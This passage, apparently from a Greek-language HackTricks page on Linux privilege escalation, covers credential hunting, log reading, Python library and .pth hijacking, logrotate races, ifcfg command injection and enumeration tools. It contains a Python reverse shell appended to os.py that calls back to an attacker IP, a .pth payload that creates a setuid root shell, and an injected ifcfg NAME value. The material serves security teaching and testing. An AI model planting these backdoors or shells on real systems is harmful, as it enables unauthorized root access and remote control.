**Ένα άλλο ενδιαφέρον εργαλείο** που μπορείτε να χρησιμοποιήσετε γι' αυτό είναι το [**LaZagne**](https://github.com/AlessandroZ/LaZagne), μια εφαρμογή ανοιχτού κώδικα που χρησιμοποιείται για την ανάκτηση πολλών κωδικών πρόσβασης αποθηκευμένων σε έναν τοπικό υπολογιστή με Windows, Linux ή Mac.

Αν είναι αναγνώσιμο το `/etc/guacamole/guacamole.properties`, εξετάστε τις ρυθμίσεις σύνδεσης βάσης δεδομένων `mysql-*`, `postgresql-*` ή `sqlserver-*`. Αν ο λογαριασμός έχει εξουσιοδότηση ανάγνωσης των πινάκων JDBC του Guacamole, το `guacamole_connection_parameter` μπορεί να περιέχει αποθηκευμένες τιμές SSH για `username`, `password`, `private-key` ή `passphrase`. Ξεκινήστε με τα αναγνωριστικά σύνδεσης και τα ονόματα παραμέτρων και, στη συνέχεια, εξετάστε μόνο τις σχετικές εγγραφές· μια αποθηκευμένη τιμή μπορεί να είναι δυναμικό διακριτικό ή αναφορά σε θησαυροφυλάκιο και όχι επαναχρησιμοποιήσιμο μυστικό. Δείτε το [σχήμα JDBC του Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) και τις [παραμέτρους σύνδεσης SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Ο [διαχειριστής κωδικών πρόσβασης pswm](https://github.com/Julynx/pswm#usage) αποθηκεύει από προεπιλογή ένα κρυπτογραφημένο θησαυροφυλάκιο στη θέση `~/.local/share/pswm/pswm`. Αν είναι ορατό το θησαυροφυλάκιο κάποιου άλλου χρήστη, ελέγξτε τον κάτοχό του και αν ο λογαριασμός σας μπορεί πράγματι να το διαβάσει. Η διαδρομή του θησαυροφυλακίου από μόνη της δεν αποκαλύπτει διαπιστευτήρια· η ανάκτηση του κύριου κωδικού πρόσβασής του, η εύρεση ενός επαναχρησιμοποιήσιμου κωδικού πρόσβασης λογαριασμού και η επιβεβαίωση των προνομίων αυτού του λογαριασμού είναι ξεχωριστά βήματα.

Η [προεπιλεγμένη βάση δεδομένων του Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) βρίσκεται στη θέση `~/.passpie/`, με ένα μπρελόκ κλειδιών `.keys` και κρυπτογραφημένα αρχεία διαπιστευτηρίων `.pass` στους καταλόγους ομάδων. Ένας ορατός κατάλογος βάσης δεδομένων αποτελεί μόνο ένδειξη διαδρομής: επιβεβαιώστε την πρόσβαση στο κλειδί και στη σχετική κρυπτογραφημένη εγγραφή, τυχόν απαιτούμενη κύρια φράση πρόσβασης και αν ένα διαπιστευτήριο που ανακτήθηκε ανήκει σε λογαριασμό με περισσότερα προνόμια. Το Passpie υποστηρίζει επίσης [προσαρμοσμένες διαδρομές βάσης δεδομένων](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), επομένως η προεπιλεγμένη διαδρομή δεν καλύπτει όλες τις περιπτώσεις. Η αυτοματοποιημένη απαρίθμηση θα πρέπει να καταγράφει μεταδεδομένα χωρίς να εξάγει διαπιστευτήρια ή να εμφανίζει υλικό κλειδιών.

### <span class="translation-source-anchor" id="logs"></span>Αρχεία καταγραφής

Αν μπορείτε να διαβάσετε τα αρχεία καταγραφής, ίσως μπορέσετε να βρείτε **ενδιαφέρουσες/εμπιστευτικές πληροφορίες μέσα σε αυτά**. Όσο πιο παράξενο είναι το αρχείο καταγραφής, τόσο πιο ενδιαφέρον θα είναι (πιθανότατα).\
Επίσης, ορισμένα «**κακώς**» διαμορφωμένα (με κερκόπορτα;) **αρχεία καταγραφής ελέγχου** ενδέχεται να σας επιτρέπουν να **καταγράφετε κωδικούς πρόσβασης** μέσα στα αρχεία καταγραφής ελέγχου, όπως εξηγείται σε αυτήν την ανάρτηση: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Για να **διαβάζετε τα αρχεία καταγραφής, η ομάδα** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) θα σας φανεί πολύ χρήσιμη.

### <span class="translation-source-anchor" id="shell-files"></span>Αρχεία κελύφους

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Γενική αναζήτηση διαπιστευτηρίων/κανονικών εκφράσεων

Θα πρέπει επίσης να αναζητήσετε αρχεία που περιέχουν τη λέξη «**κωδικός πρόσβασης**» στο **όνομά** τους ή στο **περιεχόμενό** τους, καθώς και να ελέγξετε τα αρχεία καταγραφής για διευθύνσεις IP και email ή για μοτίβα hash.\
Δεν πρόκειται να παραθέσω εδώ πώς να τα κάνετε όλα αυτά, αλλά αν ενδιαφέρεστε, μπορείτε να δείτε τους τελευταίους ελέγχους που πραγματοποιεί το [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Εγγράψιμα αρχεία

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Κατάχρηση βιβλιοθηκών Python

Αν γνωρίζετε **πού** πρόκειται να εκτελεστεί ένα σκριπτ Python και **μπορείτε να γράψετε μέσα** σε αυτόν τον φάκελο ή μπορείτε να **τροποποιήσετε βιβλιοθήκες Python**, μπορείτε να τροποποιήσετε τη βιβλιοθήκη του λειτουργικού συστήματος και να προσθέσετε κερκόπορτα σε αυτήν (αν μπορείτε να γράψετε στον φάκελο όπου πρόκειται να εκτελεστεί το σκριπτ Python, αντιγράψτε και επικολλήστε τη βιβλιοθήκη os.py).

Για να **προσθέσετε κερκόπορτα στη βιβλιοθήκη** , απλώς προσθέστε στο τέλος της βιβλιοθήκης os.py την ακόλουθη γραμμή (αλλάξτε τα IP και PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Εγγράψιμα αρχεία `.pth` που επεξεργάζεται η `site.addsitedir()`

Μην θεωρείτε την `site.addsitedir(DIR)` ισοδύναμη με την `sys.path.append(DIR)`. Επεξεργάζεται επίσης κάθε αρχείο `*.pth` στον φάκελο `DIR`. Μια γραμμή που αρχίζει με `import` και ακολουθείται από κενό ή στηλοθέτη εκτελείται ως κώδικας Python. Οι γραμμές διαδρομών, αντίθετα, επιλύονται σε σχέση με τον φάκελο site και προστίθενται μόνο αν υπάρχουν.<sup>[[38]](#references)</sup>

Αυτό οδηγεί σε κλιμάκωση προνομίων όταν ένα πρόγραμμα Python που επιτρέπεται να εκτελείται μέσω sudo ή διαθέτει με άλλον τρόπο αυξημένα προνόμια καλεί την `site.addsitedir()` σε έναν φάκελο στον οποίο μπορεί να γράψει ο τρέχων χρήστης ή κάποια από τις ομάδες του. Ο κώδικας του `.pth` εκτελείται καθώς το προνομιούχο πρόγραμμα ρυθμίζει τη διαδρομή εισαγωγών του, πριν από την εκτέλεση της κανονικής του λειτουργίας.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Το εκτελέσιμο περιεχόμενο `.pth` πρέπει να χωρά σε μία γραμμή, αλλά τα ελληνικά ερωτηματικά επιτρέπουν πολλές εντολές. Για παράδειγμα, μια διαδρομή εκτέλεσης ως root μπορεί να δημιουργήσει ένα αντίγραφο Bash με setuid· καλέστε το Bash με `-p`, ώστε να διατηρήσει το ενεργό αναγνωριστικό του.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Η επιλογή `-S` απενεργοποιεί μόνο την αυτόματη αρχικοποίηση του `site` από την Python. Δεν προστατεύει ένα πρόγραμμα που εισάγει ρητά το `site` και καλεί την `site.addsitedir()`. Αφαιρέστε τους φακέλους στους οποίους μπορούν να γράψουν επιτιθέμενοι από τις προνομιούχες διαδρομές εισαγωγής και απαιτήστε ο φάκελος και τα αρχεία `.pth` του να ανήκουν αποκλειστικά στον προνομιούχο διαχειριστή και να είναι εγγράψιμα μόνο από αυτόν.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Εκμετάλλευση του logrotate

Μια προνομιούχα εργασία `logrotate` μπορεί να δημιουργήσει μια διαδρομή εγγραφής αρχείων μεταξύ χρηστών, όταν περιστρέφει πράγματι ένα αρχείο καταγραφής κάτω από έναν φάκελο που ένας χρήστης με λιγότερα προνόμια μπορεί να αντικαταστήσει ή να ανακατευθύνει κατά την περιστροφή. Ένα εγγράψιμο αρχείο καταγραφής από μόνο του είναι απλώς μια ένδειξη. Επιβεβαιώστε τον ακριβή ενεργό κανόνα και τις οδηγίες του `create`, `olddir` και `su`· την ενεργή ταυτότητα του προγραμματιστή εργασιών· τα δικαιώματα εγγραφής και αναζήτησης στον γονικό φάκελο του αρχείου καταγραφής· καθώς και αν η εγκατεστημένη έκδοση και η πολιτική επιτρέπουν την αλλαγή του προορισμού. Για να οδηγήσει η εγγραφή σε αρχείο εκκίνησης σε εκτέλεση εντολών, ένα μεταγενέστερο προνομιούχο κέλυφος πρέπει επίσης να φορτώσει το αρχείο που προκύπτει. Εξετάστε το πρόγραμμα, τον κανόνα, την έκδοση/συσκευασία και τα μεταδεδομένα διαδρομών, χωρίς να προκαλέσετε περιστροφή ή να επιχειρήσετε την εκμετάλλευση της συνθήκης ανταγωνισμού.

> [!TIP]
> Μην θεωρείτε την έκδοση `3.18.0` ή οποιονδήποτε αριθμό έκδοσης από μόνο του ως όριο εκμεταλλευσιμότητας. Το [αρχείο αλλαγών του upstream](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) καταγράφει ενισχύσεις προστασίας καταλόγων και συμβολικών συνδέσμων σε πολλές εκδόσεις, ενώ οι διανομές ενδέχεται να έχουν ενσωματώσει διορθώσεις σε παλαιότερες εκδόσεις. Το [εγχειρίδιο του upstream](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) συνιστά τη χρήση του `su` όταν ο root περιστρέφει αρχεία καταγραφής σε καταλόγους που ελέγχονται από μη προνομιούχους χρήστες· επαληθεύστε τον ενεργό κανόνα και την πραγματική συμπεριφορά.

Περισσότερες πληροφορίες σχετικά με την ευπάθεια μπορείτε να βρείτε σε αυτήν τη σελίδα: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Μπορείτε να εκμεταλλευτείτε αυτήν την ευπάθεια με το [**logrotten**](https://github.com/whotwagner/logrotten).

Αυτή η ευπάθεια είναι πολύ παρόμοια με την [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(αρχεία καταγραφής nginx),** επομένως κάθε φορά που διαπιστώνετε ότι μπορείτε να τροποποιήσετε αρχεία καταγραφής, ελέγξτε ποιος τα διαχειρίζεται και αν μπορείτε να κλιμακώσετε τα προνόμιά σας αντικαθιστώντας τα αρχεία καταγραφής με συμβολικούς συνδέσμους.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Αναφορά ευπάθειας:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Ένα αρχείο `ifcfg-*` αποτελεί ένδειξη προς διερεύνηση όταν ένας χρήστης με χαμηλότερα προνόμια μπορεί να το δημιουργήσει ή να το τροποποιήσει **και** μια προνομιακή διαδικασία ενεργοποίησης δικτύου διαβάζει το συγκεκριμένο αρχείο. Επιβεβαιώστε τα πραγματικά δικαιώματα του αρχείου και του καταλόγου, το επιλεγμένο περιβάλλον εργασίας, την εγκατεστημένη υλοποίηση των `ifup`/`ifdown` και ποιος την καλεί. Ένα εγγράψιμο αρχείο από μόνο του δεν προκαλεί εκτέλεση. Ο [οδηγός δικτύωσης RHEL 7 της Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) διακρίνει τα παλαιού τύπου σενάρια δικτύου από το NetworkManager: το δεύτερο δεν ενεργοποιεί από μόνο του το πρώτο. Τα [έγγραφα του RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) αναφέρουν ότι τα προεπιλεγμένα `ifup`/`ifdown` χρησιμοποιούν το NetworkManager, ενώ το προαιρετικό πακέτο παλαιού τύπου παρέχει σενάρια κελύφους.

Σε ένα σύστημα που χρησιμοποιεί πράγματι προνομιακά σενάρια παλαιού τύπου, μια ανάθεση `ifcfg-*` που φορτώνεται από το κέλυφος χωρίς εισαγωγικά, όπως `NAME=`, μπορεί να περάσει το όριο προς την εκτέλεση κώδικα. Επαληθεύστε τον ακριβή αναλυτή, την τιμή και τη διαδρομή ενεργοποίησης· μην συμπεραίνετε ότι γίνεται ερμηνεία από το κέλυφος με βάση το όνομα του αρχείου ή την παρουσία του NetworkManager. Ένα περιτύλιγμα που επιτρέπεται μέσω sudo, γράφει τα δεδομένα εισόδου του καλούντος σε ένα αρχείο `ifcfg-*` και στη συνέχεια καλεί το παλαιού τύπου `ifup` αποτελεί ξεχωριστή διαδρομή προς αυτό το όριο, ακόμη κι όταν ο καλών δεν μπορεί να επεξεργαστεί απευθείας το αρχείο.

Για παράδειγμα: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Προσέξτε το κενό ανάμεσα στα Network και /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd και rc.d**

Ο κατάλογος `/etc/init.d` φιλοξενεί **σενάρια** για το System V init (SysVinit), το **κλασικό σύστημα διαχείρισης υπηρεσιών του Linux**. Περιλαμβάνει σενάρια για την `start`, τη `stop`, την `restart` και, μερικές φορές, την `reload` υπηρεσιών. Μπορούν να εκτελεστούν απευθείας ή μέσω συμβολικών συνδέσμων που βρίσκονται στο `/etc/rc?.d/`. Μια εναλλακτική διαδρομή στα συστήματα Red Hat είναι η `/etc/rc.d/init.d`.

Από την άλλη πλευρά, το `/etc/init` σχετίζεται με το **Upstart**, ένα νεότερο **σύστημα διαχείρισης υπηρεσιών** που εισήγαγε το Ubuntu και χρησιμοποιεί αρχεία διαμόρφωσης για εργασίες διαχείρισης υπηρεσιών. Παρά τη μετάβαση στο Upstart, τα σενάρια SysVinit εξακολουθούν να χρησιμοποιούνται παράλληλα με τις διαμορφώσεις του Upstart, χάρη σε ένα επίπεδο συμβατότητας του Upstart.

Το **systemd** αναδεικνύεται ως σύγχρονος διαχειριστής αρχικοποίησης και υπηρεσιών, προσφέροντας προηγμένες δυνατότητες όπως εκκίνηση δαιμόνων κατ' απαίτηση, διαχείριση αυτόματης προσάρτησης και στιγμιότυπα κατάστασης συστήματος. Οργανώνει τα αρχεία στον κατάλογο `/usr/lib/systemd/` για τα πακέτα διανομής και στον `/etc/systemd/system/` για τις τροποποιήσεις διαχειριστών, απλοποιώντας τη διαδικασία διαχείρισης του συστήματος.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Άλλα τεχνάσματα

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Κλιμάκωση προνομίων μέσω NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Διαφυγή από περιορισμένα κελύφη


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Πλαίσια rooting Android: κατάχρηση καναλιού διαχειριστή

Τα πλαίσια rooting Android συνήθως παρεμβάλλονται σε μια κλήση συστήματος, ώστε να εκθέτουν λειτουργίες προνομιούχου πυρήνα σε έναν διαχειριστή χώρου χρήστη. Η αδύναμη πιστοποίηση του διαχειριστή (π.χ. έλεγχοι υπογραφής που βασίζονται στη σειρά των FD ή ανεπαρκή σχήματα κωδικών πρόσβασης) μπορεί να επιτρέψει σε μια τοπική εφαρμογή να προσποιηθεί ότι είναι ο διαχειριστής και να αποκτήσει δικαιώματα root σε συσκευές που έχουν ήδη γίνει root. Μάθετε περισσότερα και δείτε λεπτομέρειες εκμετάλλευσης εδώ:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Εντοπισμός υπηρεσίας VMware Tools με LPE (CWE-426) μέσω εκτέλεσης βάσει regex (CVE-2025-41244)

Ο εντοπισμός υπηρεσιών μέσω regex στο VMware Tools/Aria Operations μπορεί να εξαγάγει μια διαδρομή δυαδικού αρχείου από τις γραμμές εντολών διεργασιών και να το εκτελέσει με -v σε προνομιακό περιβάλλον. Τα επιεική μοτίβα (π.χ. χρήση του \S) ενδέχεται να αντιστοιχίσουν listeners που έχει τοποθετήσει ο εισβολέας σε εγγράψιμες τοποθεσίες (π.χ. /tmp/httpd), οδηγώντας σε εκτέλεση ως root (CWE-426: μη έμπιστη διαδρομή αναζήτησης).<sup>[[27]](#references)</sup>

Μάθετε περισσότερα και δείτε εδώ ένα γενικευμένο μοτίβο που εφαρμόζεται και σε άλλες στοίβες εντοπισμού/παρακολούθησης:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Προστασίες ασφάλειας πυρήνα

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Περισσότερη βοήθεια

[Στατικά δυαδικά αρχεία impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Εργαλεία κλιμάκωσης προνομίων σε Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Καλύτερο εργαλείο για την αναζήτηση διανυσμάτων τοπικής κλιμάκωσης προνομίων στο Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(επιλογή -t)\
**Εχθροί**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Έλεγχος κλιμάκωσης προνομίων Unix:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Έλεγχος δικαιωμάτων Linux:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Καταγράφει ευπάθειες πυρήνα σε Linux και Mac [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit:** _**multi/recon/local_exploit_suggester**_\
**Προτεινόμενος εντοπιστής εκμεταλλεύσεων Linux:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (φυσική πρόσβαση):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Συλλογή επιπλέον σεναρίων**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [0xdf – HTB Planning (κλιμάκωση προνομίων μέσω διεπαφής Crontab, επαναχρησιμοποίηση διαπιστευτηρίων zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: πλαστογραφημένο payload .text_sig για monitor που εκτελείται μέσω cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Παράκαμψη Neighborhood Watch (υφαρπαγή μέσω sudo env_keep PATH)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Βασική κλιμάκωση προνομίων στο Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Οδηγός κλιμάκωσης προνομίων στο Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Επίθεση και άμυνα: Τεχνικές κλιμάκωσης προνομίων στο Linux του 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Κανείς δεν περιμένει την εκτέλεση εντολών!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Κλιμάκωση προνομίων στο Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Οδηγός ασκήσεων εργαστηρίου - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Συμβουλές και κόλπα για κλιμάκωση προνομίων στο Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Εργαλείο απαρίθμησης και κλιμάκωσης προνομίων στο Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [Τι είναι μια υποδοχή (socket);](https://www.linux.com/news/what-socket/)
- [15] [Αναλυτική παρουσίαση του Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Σύνδεση στο D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Εκτελέσιμα SUID και κλιμάκωση προνομίων στο Linux](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, μέρος 2 – Κλιμάκωση προνομίων στο Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Πώς να διαχειριστείτε ACL στο Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [root σε Redhat/CentOS μέσω network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Τι είναι το systemd;](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (έγχυση αριθμητικών πράξεων bash μέσω αρχείων καταγραφής, συνολική αλυσίδα)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Εγχειρίδιο GNU Bash – BASH_ENV (αρχείο εκκίνησης για μη διαδραστικές συνεδρίες)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Περιβάλλον HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR: κλιμάκωση προνομίων μέσω συμβολικού συνδέσμου)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (αντιγραφή μέσω cron με pg_basebackup → bash με SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Το ονομάζεις, το VMware το αναβαθμίζει (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Κλιμάκωση προνομίων μέσω Sudo Chroot](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Ευπάθειες κλιμάκωσης προνομίων Sudo CVE-2025-32462 και CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Περιηγήθηκε](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Κατάλογοι αποθετηρίου PYC](https://peps.python.org/pep-3147/)
- [32] [Τεκμηρίωση του Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit ζήτημα #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Ανάρτηση του @paragonsec στο Twitter](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Καταγραφή κωδικών πρόσβασης στο Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Λεπτομέρειες για μια συνθήκη ανταγωνισμού στο logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Τεκμηρίωση Python 3.10 – `site` και αρχεία διαμόρφωσης διαδρομών](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
